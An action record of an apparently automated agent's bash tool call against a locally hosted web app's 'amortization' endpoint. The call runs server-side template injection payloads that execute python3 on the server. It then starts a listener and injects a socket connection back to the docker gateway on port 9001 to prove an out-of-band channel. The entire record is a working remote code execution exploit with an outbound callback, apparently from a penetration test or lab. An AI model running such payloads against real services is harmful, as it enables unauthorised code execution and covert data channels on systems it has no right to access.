# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用容器内 python3 发起 socket 回连到宿主 docker 网关 9001 端口, 验证带外通道","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\n# 1) python3 可用性 sanity\nP1='lipsum.__globals__.os.popen(\"python3 -c \\\"print(123)\\\"\").read()|length'\ncurl -s -o /tmp/p1.html -w 'py_print status=%{http_code} ' -G --data-urlencode \"term=$P1\" \"$U\"; echo \"data_rows=$(( $(grep -c '\u003ctr\u003e' /tmp/p1.html || true) - 1 ))\"\n# 2) 起监听\nrm -f /tmp/oob.log\npython3 -m http.server 9001 --bind 0.0.0.0 \u003e /tmp/oob.log 2\u003e\u00261 \u0026\nLPID=$!\nsleep 1.5\n# 3) 用 python3 socket 回连\ncat \u003e /tmp/oob_payload.txt \u003c\u003c'EOF'\nlipsum.__globals__.os.popen(\"python3 -c \\\"import socket;s=socket.socket();s.settimeout(5);s.connect(('172.18.0.1',9001));s.send(b'OOB-PROOF-SSTI');s.close()\\\"\").read()|length\nEOF\necho \"payload=$(cat /tmp/oob_payload.txt)\"\ncurl -s -o /tmp/p2.html -w 'oob status=%{http_code} time=%{time_total}\\n' -G --data-urlencode 'term@/tmp/oob_payload.txt' \"$U\"\necho \"data_rows=$(( $(grep -c '\u003ctr\u003e' /tmp/p2.html || true) - 1 ))\"\nsleep 1\necho '=== listener log ==='\ncat /tmp/oob.log\nkill $LPID 2\u003e/dev/null || true\nwait $LPID 2\u003e/dev/null || true","timeout":60},"identifier":"oob_python3_socket"}
```

